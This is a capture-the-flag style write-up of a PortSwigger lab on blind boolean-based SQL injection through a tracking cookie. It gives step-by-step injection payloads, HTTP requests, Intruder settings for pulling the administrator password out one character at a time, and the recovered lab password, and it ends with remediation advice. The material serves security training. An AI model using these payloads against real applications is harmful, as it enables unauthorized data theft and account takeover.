# Lab: Blind SQL injection with conditional responses
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-exploiting-blind-sql-injection-by-triggering-conditional-responses/sql-injection/blind/lab-conditional-responses)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (Blind / Boolean-based)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned, and no error messages are displayed. But the application includes a "Welcome back" message in the page if the query returns any rows. We need to retrieve `username` and `password` from the `users` table to log in to the `administrator` account.

---

> [!NOTE]
> **Tooling Note:**  
> In this write-up, I am using **[opentrap](https://opentrap.github.io/opentrap/)** (an open-source project inspired by Burp Suite) to leverage its Intruder capabilities without the heavy request-throttling imposed by Burp Suite Community Edition.  
> You can effortlessly follow along using **Burp Suite Professional**, the **Turbo Intruder** extension, or by writing your own automation script (a ready-to-use Python script is provided in Section 3 of this document).

---

## 1. Analysis

- **Vulnerable Parameter:** `TrackingId` cookie (sent via `Cookie: TrackingId=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT TrackingId FROM tracking WHERE TrackingId = '<COOKIE_VALUE>';
  ```
- **Detection & Oracle Behavior:**
  - The application queries the tracking database on every request containing the `TrackingId` cookie.
  - Query results are never printed in the HTML response, and database errors are quietly handled or discarded.
  - However, the server exhibits a distinctive **Boolean Oracle**:
    - **`TRUE` Condition:** If the SQL query returns one or more records, the server prints a `"Welcome back!"` message somewhere within the page body.
    - **`FALSE` Condition:** If the query returns zero rows or if an injected condition evaluates to false, the `"Welcome back!"` banner is completely omitted.

By appending arbitrary boolean expressions to the cookie value, we can systematically extract data from the database one bit at a time based solely on whether `"Welcome back!"` appears in the response.

---

## 2. Exploitation

### Step 1: Verifying the injection point & confirming the Boolean Oracle
To confirm whether we have control over the SQL query's logic, we test with complementary true and false conditions.

- **Testing TRUE condition:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=1--+-; session=...
  ```
  - **Result:** The response returns HTTP 200 and includes `"Welcome back!"`.

  ![Step 1](images/step1_1.png)

- **Testing FALSE condition:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+1=2--+-; session=...
  ```
  - **Result:** The response returns HTTP 200, but the `"Welcome back!"` text is absent.

$\Rightarrow$ This confirms that the cookie is concatenated directly into the SQL query without sanitization, and the presence of `"Welcome back!"` acts as our Boolean oracle.

![Step 1](images/step1_2.png)

---

### Step 2: Confirming the existence of the `users` table and `administrator` account
Before investing time into brute-forcing data, we check whether our anticipated target table (`users`) and account (`administrator`) actually exist in the database.

- **Payload:**
  ```sql
  xyz'+OR+(SELECT+'x'+FROM+users+WHERE+username='administrator')='x'--+-
  ```
- **Request:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'+OR+(SELECT+'x'+FROM+users+WHERE+username='administrator')='x'--+-; session=...
  ```
- **Result:** The `"Welcome back!"` greeting is displayed in the response. This proves that a table named `users` exists and contains an account with `username = 'administrator'`.

![Step 2](images/step2.png)

---

### Step 3: Determining the password length
Next, we determine how many characters long the administrator's password is. This tells us the exact boundary for the character-by-character extraction step.

- **Payload:**
  ```sql
  xyz'+OR+(SELECT+LENGTH(password)+FROM+users+WHERE+username='administrator')=§1§--+-
  ```
- **Intruder / Opentrap Configuration:**
  - **Attack Type:** `Sniper`
  - **Payload Marker:** Set on the comparison integer (`§1§`).
  - **Payload Options:** Numbers from `1` to `50`, step `1`.
  - **Detect:** Sort the responses list by content length. We can observe that the response corresponding to length 20 is larger than the others due to the presence of the "Welcome back!" message.

- **Result:** Payload 20 matched "Welcome back!" and returned a response length distinct from the others.  
  $\Rightarrow$ The administrator's password is confirmed to be exactly **20 characters** long.

![Step 3](images/step3.png)

---

### Step 4: Extracting the password character by character
With the password length established, we iterate through each position (from 1 to 20) and test against alphanumeric characters using the `SUBSTRING()` function.

- **Payload:**
  ```sql
  xyz'+OR+(SELECT+SUBSTRING(password,§1§,1)+FROM+users+WHERE+username='administrator')='§a§'--+-
  ```
- **Intruder / Opentrap Configuration:**
  - **Attack Type:** `Cluster Bomb`
  - **Payload 1 (Character Index):** Numbers from `1` to `20`, step `1`.
  - **Payload 2 (Candidate Character):** Alphanumeric character set (`a-z`, `0-9`) (the lab hints that the password only consists lowercase alphanumeric characters).
  - **Detect:** Exactly 20 payloads returned a distinct content length compared to the others because they triggered the "Welcome back!" message.

- **Result:** Sorting the successful responses by position 1 through 20 reveals the full password string. The reconstructed password for this lab instance is `u0gjcap0sdm80g2mn1bq`.

![Step 4](images/step4.png)

---

### Step 5: Logging in as the administrator
With the extracted password `u0gjcap0sdm80g2mn1bq`:
1. Navigate to the `/login` endpoint.
2. Submit the username `administrator` alongside the recovered password.
3. The application authenticates our session with administrative privileges, and the lab banner updates to **Solved**.

![Step 5](images/step5.png)

---

## 3. Automation Script
For those who do not have access to Burp Suite Professional or prefer command-line automation over GUI tools like Opentrap, a complete Python exploit script is provided in the [`script/`](script/) directory:
- **File:** [`script/exploit.py`](script/exploit.py)
- **Description:** Automates Boolean Oracle verification, dynamically determines the administrator's password length, and extracts each character using boolean-based blind SQL injection with live console feedback.

![Script result](images/script.png)

---

## 4. Impact
- **Sensitive Data Exfiltration:** Even without in-band output or database error messages, an attacker can extract confidential information by using boolean logic.
- **Administrative Account Compromise:** By retrieving password hashes or plaintext credentials from the database, attackers can gain full unauthorized control over the web application.

---

## 5. Remediation
- **Parameterized Queries (Prepared Statements):** Bind all user input using query parameters instead of joining strings directly into SQL queries. This rule applies to cookies and HTTP headers just as much as form fields, ensuring the database treats incoming data strictly as literal values rather than executable commands.
- **Strict Input Validation:** Enforce an allowlist or regex format check on the `TrackingId` cookie to drop malformed requests containing unexpected characters before they reach the database.
- **Principle of Least Privilege:** Restrict the web application database account to only the tables it requires. An analytics tracking feature should never have read access to sensitive tables like `users`.
